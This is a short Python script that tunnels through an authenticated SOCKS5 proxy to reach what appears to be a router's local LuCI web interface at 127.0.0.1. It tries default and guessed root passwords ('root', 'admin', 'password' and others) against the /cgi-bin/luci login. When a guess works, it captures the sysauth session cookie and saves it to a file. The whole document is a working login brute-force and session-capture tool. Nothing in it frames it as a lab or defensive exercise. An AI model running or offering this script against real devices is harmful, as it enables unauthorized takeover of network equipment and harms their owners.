import socket, struct, urllib.parse

PROXY=('203.0.113.13',22581)

def conn():
    s=socket.socket();s.settimeout(9);s.connect(PROXY);s.sendall(bytes([5,1,2]));s.recv(2)
    U,W=b'<USERNAME>',b'<REDACTED_PASSWORD>';s.sendall(bytes([1,len(U)])+U+bytes([len(W)])+W);s.recv(2)
    s.sendall(bytes([5,1,0,1])+socket.inet_aton('127.0.0.1')+struct.pack('>H',80));s.recv(10);return s

def request(method,path,body=b'',cookie=''):
    s=conn()
    c=f'Cookie: {cookie}\r\n' if cookie else ''
    ct='application/x-www-form-urlencoded' if body else ''
    req=(f'{method} {path} HTTP/1.1\r\nHost: 127.0.0.1\r\n{c}'
         f'Content-Type: {ct}\r\nContent-Length: {len(body)}\r\nConnection: close\r\n\r\n').encode()+body
    s.sendall(req)
    d=b''
    try:
        while True:
            x=s.recv(8192)
            if not x:break
            d+=x
            if len(d)>400000:break
    except:pass
    s.close()
    return d

for pw in ['<REDACTED_PASSWORD>','<USERNAME>2007','<REDACTED_PASSWORD>','password','root','admin']:
    body=urllib.parse.urlencode({'username':'root','password':pw,'login':'Login'}).encode()
    r=request('POST','/cgi-bin/luci',body)
    head=r.split(b'\r\n\r\n')[0].decode('utf-8','replace')
    status=head.split('\r\n')[0]
    cookies=[l for l in head.split('\r\n') if l.lower().startswith('set-cookie')]
    sid=None
    for c in cookies:
        if 'sysauth' in c.lower():
            sid=c.split(':',1)[1].strip().split(';')[0]
    print(f'pw={pw:16s} {status} cookie={cookies[:1]}')
    if sid:
        print('  >>> LOGIN OK, sid cookie:',sid)
        open('luci_cookie.txt','w').write(sid)
        break
